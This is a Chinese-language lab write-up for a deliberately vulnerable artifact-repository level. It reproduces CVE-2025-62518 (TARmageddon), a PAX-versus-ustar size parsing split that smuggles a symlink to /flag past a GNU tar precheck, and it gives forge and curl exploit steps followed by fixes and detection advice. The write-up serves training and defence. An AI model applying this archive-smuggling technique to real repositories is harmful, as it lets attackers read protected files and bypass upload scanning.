# 27 入库扫描（Ingot Repo）WriteUp

## 1. 关卡信息

- 系统：Ingot Repo（制品仓库，RAW hosted 仓库语义）
- 栈：Rust 1（tokio，自实现 HTTP 服务）+ GNU tar（预检）+ astral-tokio-tar 0.5.5（入库扫描）
- 镜像：upload-labs-next/ingot-27:1；容器内端口 8080，宿主默认 18427（仅 127.0.0.1）
- flag：环境变量 LAB_FLAG 写入容器 /flag（root 444，应用用户 ingot 可读）
- 机制依据：CVE-2025-62518（TARmageddon），astral-tokio-tar / tokio-tar < 0.5.6 的 PAX size 与 ustar 基头 size 解析分歧；业务锚点为 GlacierCTF 题（见 docs/WriteUp/LEVEL-SPECS.md 第 27 行）

## 2. 环境与启动

```bash
cd upload-labs-next
docker compose -f systems/ingot-repo/levels/27-ingest-scan/docker/docker-compose.yaml up -d --build
# 测试（含构建）：
LAB_PORT=18427 bash systems/ingot-repo/levels/27-ingest-scan/checks/solve.sh
```

依赖：rust:1-slim 构建镜像；cargo 走 index.crates.io 稀疏索引（本机实测可达）；运行时容器内含 GNU tar 与修复版解析器 ingot-refcheck（astral-tokio-tar 0.5.6，仅作版本对照维护工具，不对页面暴露）。

## 3. 业务链路

玩家可见页面：

1. `/` 仓库总览：hosted 仓库 ingot-hosted 状态表；
2. `/browse` 制品列表：名称、大小、预检结论、扫描入口、上传时间；
3. `/upload` 上传制品包（.tar，≤32 MB，ustar 魔数校验）；
4. `/precheck?id=` 预检报告：GNU tar `tar -tvf` 列出条目，策略“仅允许常规文件与目录”，通过后出现「确认入库」；
5. POST `/ingest?id=` 执行入库扫描（tokio-tar 0.5.5 解析，条目登记并写入存储）；
6. `/scan?id=` 入库扫描报告：扫描端登记的条目表；
7. `/repository/ingot-hosted/<路径>` 按条目路径下载制品内容。

正常流程：上传正常 tar → 预检通过 → 确认入库 → 扫描报告列出全部条目 → 按路径下载。

## 4. 相关源码

- `systems/ingot-repo/levels/27-ingest-scan/src/src/main.rs`
  - 第 10 行：`SCAN_ENGINE` 声明扫描引擎 tokio-tar 0.5.5
  - 第 110 行 `precheck()`：调用 GNU tar `tar -tvf` 列条目并执行“仅常规文件与目录”策略
  - 第 145 行 `ingest_scan()`：用 astral-tokio-tar 0.5.5 逐条目解析并写入存储；第 179–186 行把符号链接条目原样落盘
  - 第 436 行 `handle_download()`：按条目相对路径 `fs::read` 返回存储内容（跟随符号链接）
  - 第 453 行 `handle_upload()` / 第 480 行 `handle_ingest()`：上传、预检与入库串联；预检未过返回 409
- `systems/ingot-repo/levels/27-ingest-scan/src/seed/forge.py`：三类测试归档的字节级构造器（normal / link / crafted）
- `systems/ingot-repo/levels/27-ingest-scan/refcheck/src/main.rs`：0.5.6 修复版对照列条目工具

## 5. 根因

`ingest_scan()` 使用的 astral-tokio-tar 0.5.5 在处理“PAX 扩展头声明 size 与 ustar 基头 size 不一致”的归档时，按基头 size（0）推进读指针，把 PAX 声明的数据区当作后续条目头继续解析；而预检使用的 GNU tar 遵循 PAX 声明 size（2048）跳过数据区。同一归档在两端呈现两个条目清单：预检只见 1 个常规文件，扫描端额外解析出隐藏在数据区里的符号链接条目并落盘，下载接口跟随该链接读到 /flag。

一句话：src/src/main.rs 第 145 行选择了解析语义与预检（第 110 行 GNU tar）不一致的 0.5.5 引擎，让 PAX size 覆盖输入越过了“预检通过即安全”这条边界。

## 6. 复现步骤

构造差异归档（PAX 声明 size=2048、基头 size=0，数据区首 512 字节为隐藏符号链接头 docs/usage.txt → /flag）：

```bash
python3 systems/ingot-repo/levels/27-ingest-scan/src/seed/forge.py crafted /tmp/crafted.tar
tar -tvf /tmp/crafted.tar        # 宿主 GNU tar 只见 notes.txt（2.0 KB）
```

浏览器/curl：

```bash
BASE=http://127.0.0.1:18427
# 上传，跟随 303 取组件 id
loc=$(curl -s -o /dev/null -w '%{redirect_url}' -F "file=@/tmp/crafted.tar" $BASE/upload)
id=${loc##*id=}
curl -s "$BASE/precheck?id=$id" | grep -o '预检通过'      # 预检通过，只见 notes.txt
curl -s -X POST "$BASE/ingest?id=$id" -o /dev/null
curl -s "$BASE/scan?id=$id" | grep -o 'docs/usage.txt'    # 扫描端登记出隐藏条目（符号链接）
curl -s "$BASE/repository/ingot-hosted/docs/usage.txt"    # 跟随链接读出 /flag 内容
```

版本对照（容器内维护工具）：

```bash
docker cp /tmp/crafted.tar <container>:/tmp/check.tar
docker exec <container> ingot-refcheck /tmp/check.tar     # 0.5.6：只见 notes.txt
```

## 7. flag 获取与验证

`GET /repository/ingot-hosted/docs/usage.txt` 返回 /flag 内容。checks/solve.sh 第 27 项断言将该响应与期望 flag 逐字节比对（cmp），第 44 项在 down -v 重置后复测仍成立。

## 8. 修复建议

1. 升级扫描引擎到 astral-tokio-tar ≥ 0.5.6（0.5.6 按 PAX size 推进，与 GNU tar 一致，本关 refcheck 已作对照）；
2. 预检与入库扫描使用同一解析器、同一条目清单，禁止“两视图”并存；
3. 入库策略在扫描端同样强制“仅常规文件与目录”，链接条目一律拒绝落盘；
4. 下载接口对存储内符号链接做 `O_NOFOLLOW` / canonicalize 校验，拒绝指向存储根之外的目标。

## 9. 与真实来源的差异声明

- 模拟了 CVE-2025-62518 的核心机制（PAX size vs 基头 size 的双视图），版本固定 astral-tokio-tar 0.5.5 / 0.5.6 对照，crate 版本在 Cargo.toml 中锁定，可回查；
- Ingot Repo 页面为按 RAW hosted 仓库语义原创实现的业务外壳，未复制 Nexus Repository 的代码、商标与文案；未取得对应产品真实后台截图（见 LEVEL-SPECS.md 第 27 行证据状态）；
- 不声称与 GlacierCTF 原题镜像逐字节一致；flag 读取依赖本关卡自建的“下载跟随符号链接”业务路径，属于机制改编。

## 10. 检测与防御视角

- 入库流水线中预检与扫描的条目清单应做一致性比对（数量、路径、类型、size），不一致即拒绝并告警；
- 存储层禁止符号链接或强制白名单目标前缀；
- 依赖扫描应把 astral-tokio-tar < 0.5.6 标记为 CVE-2025-62518 受影响版本。
